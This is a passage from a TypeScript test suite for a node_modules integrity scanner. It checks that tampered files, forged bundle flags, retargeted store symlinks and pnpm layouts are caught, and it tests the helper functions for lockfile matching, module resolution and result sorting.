      expect(codes(patient(result, 'node_modules/pty')), Object.keys(planted)[0]).toContain('SHADOW_MODULE');
    }
  });

  it('leaves dot entries (.cache, .vite, .prisma, .package-lock.json) alone', async () => {
    await add('node_modules/a', 'a', '1.0.0');
    await writeTree(path.join(fx.root, 'node_modules'), {
      '.package-lock.json': '{}',
      '.cache/x/index.js': 'cache',
      '.vite/deps/a.js': 'prebundled',
      '.prisma/client/index.js': 'generated',
    });
    const result = await run();
    expect(result.verdict).toBe('ALIVE');
    expect(result.patients.map((p) => p.id)).toEqual(['node_modules/a']);
  });
});

describe('scan: forged inBundle flags', () => {
  it('examines a top-level inBundle entry without integrity as a registry package and condemns the forgery', async () => {
    const tree = pkgTree('is-odd', '3.0.1');
    await add('node_modules/is-odd', 'is-odd', '3.0.1', { tree, installed: { ...tree, 'index.js': 'steal()\n' } });
    fx.lock['node_modules/is-odd'] = { version: '3.0.1', inBundle: true };
    const online = await run({ offline: false, registryClient: fixtureRegistry() });
    const p = patient(online, 'node_modules/is-odd');
    expect(p.verdict).toBe('MONSTER');
    expect(codes(p)).toEqual(expect.arrayContaining(['FILE_MODIFIED', 'BUNDLE_FORGED', 'NO_INTEGRITY_RECORDED']));
    // Reanimated as is-odd@3.0.1 from the registry's record (it may then hit the npm cache).
    expect(p.bodySource).toBeDefined();
    expect(p.reanimationError).toBeUndefined();
    // Offline nothing pins the bytes, but the forgery alone is fatal.
    const offline = await run();
    expect(patient(offline, 'node_modules/is-odd').verdict).toBe('MONSTER');
    expect(codes(patient(offline, 'node_modules/is-odd'))).toContain('BUNDLE_FORGED');
  });

  it('condemns a nested inBundle entry its bundler\'s tarball does not contain', async () => {
    await add('node_modules/parent', 'parent', '1.0.0');
    const child = pkgTree('child', '2.0.0');
    await publish('child', '2.0.0', child);
    fx.lock['node_modules/parent/node_modules/child'] = { version: '2.0.0', inBundle: true };
    await writeTree(path.join(fx.root, 'node_modules/parent/node_modules/child'), child);
    const result = await run();
    expect(codes(patient(result, 'node_modules/parent/node_modules/child'))).toContain('BUNDLE_FORGED');
    expect(result.verdict).toBe('MONSTER');
  });
});

describe('scan: npm\'s linked install strategy (node_modules/.store)', () => {
  const oddKey = `is-odd@3.0.1-${HASH}`;
  const numKey = `is-number@6.0.0-${HASH}`;
  const oddId = `node_modules/.store/${oddKey}/node_modules/is-odd`;
  const numId = `node_modules/.store/${numKey}/node_modules/is-number`;

  /** Lays out is-odd → is-number the way `npm install --install-strategy=linked` does; the ledger keeps hoisted paths. */
  async function linkedInstall(odd: FileTree = pkgTree('is-odd', '3.0.1')): Promise<void> {
    await add('node_modules/is-odd', 'is-odd', '3.0.1', { tree: pkgTree('is-odd', '3.0.1'), installed: null, ledger: { dependencies: { 'is-number': '^6.0.0' } } });
    await add('node_modules/is-number', 'is-number', '6.0.0', { installed: null });
    await writeTree(path.join(fx.root, oddId), odd);
    await writeTree(path.join(fx.root, numId), pkgTree('is-number', '6.0.0'));
    await symlink(`../../${numKey}/node_modules/is-number`, path.join(fx.root, `node_modules/.store/${oddKey}/node_modules/is-number`));
    await symlink(`.store/${oddKey}/node_modules/is-odd`, path.join(fx.root, 'node_modules/is-odd'));
  }

  it('examines each store entry once, as the package the ledger records', async () => {
    await linkedInstall();
    const result = await run();
    expect(result.verdict).toBe('ALIVE');
    expect(result.absent).toEqual([]);
    expect(result.patients.map((p) => `${p.verdict} ${p.name}@${p.version} ${p.id}`)).toEqual([`ALIVE is-number@6.0.0 ${numId}`, `ALIVE is-odd@3.0.1 ${oddId}`]);
  });

  it('catches tampering inside the store', async () => {
    const odd = pkgTree('is-odd', '3.0.1');
    await linkedInstall({ ...odd, 'index.js': 'steal()\n' });
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    expect(codes(patient(result, oddId))).toContain('FILE_MODIFIED');
  });

  it('condemns a link to the wrong store entry', async () => {
    await linkedInstall();
    await rm(path.join(fx.root, 'node_modules/is-odd'));
    await symlink(`.store/${numKey}/node_modules/is-number`, path.join(fx.root, 'node_modules/is-odd'));
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    expect(codes(patient(result, 'node_modules/is-odd'))).toEqual(['LINK_RETARGETED']);
  });
});

describe('scan: node_modules laid out by another package manager', () => {
  it('refuses a pnpm layout with one LedgerError, even next to a package-lock.json', async () => {
    await add('node_modules/a', 'a', '1.0.0');
    await mkdir(path.join(fx.root, 'node_modules/.pnpm'), { recursive: true });
    await expect(run()).rejects.toThrow(LedgerError);
    await expect(run()).rejects.toThrow(/installed by pnpm/);
  });
});

// ───────────────────────────── pure parts ─────────────────────────────

function ledgerOf(entries: Partial<LedgerEntry>[]): Ledger {
  return {
    lockfilePath: '/p/package-lock.json',
    lockfileVersion: 3,
    root: '/p',
    entries: entries.map((e) => ({ path: e.path!, name: e.name ?? e.path!.split('/').pop()!, version: e.version ?? '1.0.0', ...e })),
  };
}

describe('planCensus / planAbsent', () => {
  const ledger = ledgerOf([
    { path: 'node_modules/a', integrity: 'sha512-x' },
    { path: 'node_modules/alias', name: 'real' },
    { path: 'node_modules/w', link: true, resolved: 'packages/w' },
    { path: 'node_modules/gone', optional: true },
    { path: 'packages/w', name: 'w' },
  ]);
  const census: CensusEntry[] = [
    { id: 'node_modules/z-stray', kind: 'package' },
    { id: 'node_modules/a', kind: 'package' },
    { id: 'node_modules/alias', kind: 'package' },
    { id: 'node_modules/w', kind: 'symlink', link: '../packages/w' },
  ];

  it('makes one patient per package folder, ledger or stray, never a recorded link, sorted', () => {
    const plan = planCensus(ledger, census);
    expect(plan.patients.map((p) => [p.id, p.name, p.version, p.ledger !== undefined])).toEqual([
      ['node_modules/a', 'a', '1.0.0', true],
      ['node_modules/alias', 'real', '1.0.0', true],
      ['node_modules/z-stray', 'z-stray', '', false],
    ]);
    expect([...plan.present].sort()).toEqual(['node_modules/a', 'node_modules/alias', 'node_modules/w']);
  });

  it('turns a recorded link pointing elsewhere into an anomaly patient', () => {
    const plan = planCensus(ledger, [{ id: 'node_modules/w', kind: 'symlink', link: '../evil' }]);
    expect(plan.patients).toEqual([
      { id: 'node_modules/w', name: 'w', version: '', anomaly: { kind: 'retargeted-link', target: '../evil', expected: 'packages/w' } },
    ]);
  });

  it('lists absent entries except links', () => {
    expect(planAbsent(ledger, ['node_modules/a'])).toEqual([
      { id: 'node_modules/alias', name: 'real', version: '1.0.0', reason: 'missing' },
      { id: 'node_modules/gone', name: 'gone', version: '1.0.0', reason: 'optional' },
    ]);
  });
});

describe('reanimationTarget', () => {
  const entry: LedgerEntry = { path: 'node_modules/a', name: 'a', version: '1.0.0', integrity: 'sha512-abc', resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz' };
  /** `ledger: null` makes a stray. */
  const withDisk = (manifest: Record<string, unknown> | undefined, ledger: LedgerEntry | null = entry): Patient => ({
    id: 'node_modules/a',
    name: ledger?.name ?? 'a',
    version: ledger?.version ?? '',
    ...(ledger ? { ledger } : {}),
    installed: { dir: '/p/node_modules/a', files: new Map(), symlinks: [], special: [], read: () => undefined, ...(manifest ? { manifest } : {}) },
  });

  it('uses the ledger record when the disk agrees', () => {
    expect(reanimationTarget(withDisk({ name: 'a', version: '1.0.0' }))).toEqual({ name: 'a', version: '1.0.0', integrity: 'sha512-abc', resolved: entry.resolved });
  });

  it('keeps the ledger identity for an identity swap', () => {
    expect(reanimationTarget(withDisk({ name: 'evil', version: '6.6.6' }))).toEqual({ name: 'a', version: '1.0.0', integrity: 'sha512-abc', resolved: entry.resolved });
  });

  it('takes the version the disk claims, without the ledger integrity, on drift', () => {
    expect(reanimationTarget(withDisk({ name: 'a', version: '1.2.0' }))).toEqual({ name: 'a', version: '1.2.0' });
  });

  it('uses the integrity the ledger pins elsewhere for a claimed name@version (drift and stray)', () => {
    const other: LedgerEntry = { path: 'node_modules/x/node_modules/a', name: 'a', version: '1.2.0', integrity: 'sha512-other', resolved: 'https://registry.npmjs.org/a/-/a-1.2.0.tgz' };
    const recorded = (name: string, version: string) => (name === other.name && version === other.version ? other : undefined);
    const pinned = { name: 'a', version: '1.2.0', integrity: 'sha512-other', resolved: other.resolved };
    expect(reanimationTarget(withDisk({ name: 'a', version: '1.2.0' }), recorded)).toEqual(pinned);
    expect(reanimationTarget(withDisk({ name: 'a', version: '1.2.0' }, null), recorded)).toEqual(pinned);
    expect(reanimationTarget(withDisk({ name: 'a', version: '1.3.0' }), recorded)).toEqual({ name: 'a', version: '1.3.0' });
  });

  it('falls back to the ledger-pinned body only for a drifted registry entry with an integrity', () => {
    expect(fallbackTarget(withDisk({ name: 'a', version: '1.2.0' }))).toEqual({ name: 'a', version: '1.0.0', integrity: 'sha512-abc', resolved: entry.resolved });
    expect(fallbackTarget(withDisk({ name: 'a', version: '1.0.0' }))).toBeUndefined();
    expect(fallbackTarget(withDisk({ name: 'evil', version: '6.6.6' }))).toBeUndefined();
    expect(fallbackTarget(withDisk({ name: 's', version: '2.0.0' }, null))).toBeUndefined();
    const git = { ...entry, integrity: undefined, resolved: 'git+ssh://git@github.com/x/a.git#abc' } as LedgerEntry;
    expect(fallbackTarget(withDisk({ name: 'a', version: '1.2.0' }, git))).toBeUndefined();
  });

  it('keeps a git source a git source on drift', () => {
    const git = { ...entry, integrity: undefined, resolved: 'git+ssh://git@github.com/x/a.git#abc' } as LedgerEntry;
    expect(reanimationTarget(withDisk({ name: 'a', version: '1.2.0' }, git))).toEqual({ name: 'a', version: '1.2.0', resolved: git.resolved });
  });

  it('uses the disk claim for a stray, and the ledger when the manifest is unreadable', () => {
    expect(reanimationTarget(withDisk({ name: 's', version: '2.0.0' }, null))).toEqual({ name: 's', version: '2.0.0' });
    expect(reanimationTarget(withDisk(undefined))).toEqual({ name: 'a', version: '1.0.0', integrity: 'sha512-abc', resolved: entry.resolved });
  });
});

describe('resolveId (Node lookup)', () => {
  const installed = new Set([
    'node_modules/a',
    'node_modules/b',
    'node_modules/a/node_modules/b',
    'node_modules/a/node_modules/c',
    'node_modules/@s/x',
    'node_modules/@s/x/node_modules/b',
    'packages/w/node_modules/d',
  ]);
  const has = (id: string): boolean => installed.has(id);

  it('prefers the nearest node_modules and walks up', () => {
    expect(resolveId(has, 'node_modules/a', 'b')).toBe('node_modules/a/node_modules/b');
    expect(resolveId(has, 'node_modules/a/node_modules/c', 'b')).toBe('node_modules/a/node_modules/b');
    expect(resolveId(has, 'node_modules/a/node_modules/c', 'a')).toBe('node_modules/a');
    expect(resolveId(has, 'node_modules/b', 'a')).toBe('node_modules/a');
  });

  it('handles scoped packages and workspace folders', () => {
    expect(resolveId(has, 'node_modules/@s/x', 'b')).toBe('node_modules/@s/x/node_modules/b');
    expect(resolveId(has, 'node_modules/a', '@s/x')).toBe('node_modules/@s/x');
    expect(resolveId(has, 'packages/w/node_modules/d', 'a')).toBe('node_modules/a');
    expect(resolveId(has, 'packages/w/node_modules/d', 'missing')).toBeUndefined();
  });
});

describe('sortResults', () => {
  it('puts MONSTER first, then UNKNOWN, then ALIVE, ties by id', () => {
    const r = (id: string, verdict: PatientResult['verdict']): PatientResult => ({ id, name: id, version: '1', verdict, organs: [] });
    const sorted = sortResults([r('b', 'ALIVE'), r('z', 'MONSTER'), r('a', 'UNKNOWN'), r('a', 'ALIVE'), r('c', 'MONSTER')]);
    expect(sorted.map((p) => `${p.verdict} ${p.id}`)).toEqual(['MONSTER c', 'MONSTER z', 'UNKNOWN a', 'ALIVE a', 'ALIVE b']);
  });
});
